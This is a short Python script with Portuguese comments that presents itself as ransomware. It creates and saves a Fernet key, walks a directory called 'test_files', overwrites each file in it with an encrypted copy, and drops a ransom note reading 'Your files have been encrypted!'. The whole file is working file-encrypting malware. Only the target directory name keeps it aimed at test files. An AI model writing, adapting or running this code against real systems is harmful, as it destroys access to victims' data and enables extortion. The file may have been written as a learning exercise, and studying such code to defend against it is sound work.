from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar
def create_key():
  encrypt_key = Fernet.generate_key()
  with open("encrypt_key.key", "wb") as files_key:
    files_key.write(encrypt_key)

#2. Carregar a chave salva
def load_key():
  return open("encrypt_key.key", "rb").read()

#3. Criptografar um único arquivo
def encrypt_file(archive, encrypt_key):
  f = Fernet(encrypt_key)
  with open(archive, "rb") as file:
    data = file.read()
    encrypt_data = f.encrypt(data)
  with open(archive, "wb") as file:
    file.write(encrypt_data)

#4. Encontrar arquivos para criptografar
def seek_files(directory):
  path_list = []
  for root, _, files in os.walk(directory):
    for name in files:
      rootpath = os.path.join(root, name)
      if name != "ransomware.py" and not name.endswith(".key"):
        path_list.append(rootpath)
  return path_list

#5. Mensagem de resgate
def crate_message():
  with open("REED_THIS.txt", "w") as f:
    f.write("=" * 60)
    f.write("\nYour files have been encrypted!\n")
    f.write("=" * 60)

#6 Execução principal
def main():
  create_key()
  key = load_key()
  files = seek_files("test_files")
  for file in files:
    encrypt_file(file, key)
  crate_message()
  print("Ransoware executado! Arquivos criptografados!")

if __name__== "__main__":
  main()